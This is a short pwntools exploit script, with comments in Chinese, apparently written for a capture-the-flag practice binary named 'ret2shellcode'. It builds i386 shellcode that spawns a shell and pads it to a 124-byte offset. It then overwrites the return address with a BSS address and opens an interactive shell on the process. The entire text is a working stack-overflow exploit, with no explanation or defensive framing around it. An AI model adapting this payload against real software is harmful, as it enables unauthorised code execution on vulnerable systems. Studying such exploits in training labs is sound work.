from pwn import *

context(arch='i386', os='linux', log_level='debug')
sh = process('./ret2shellcode')

shellcode = asm(shellcraft.sh())

# 既然栈执行可能不稳定，且程序里有 strncpy 拷贝，我们直接跳到 BSS 段
target_addr = 0x0804a080

# 采用更大的偏移量 124，确保能盖住真实的返回地址
payload = shellcode.ljust(124, b'A') + p32(target_addr)

sh.sendline(payload)
sh.interactive()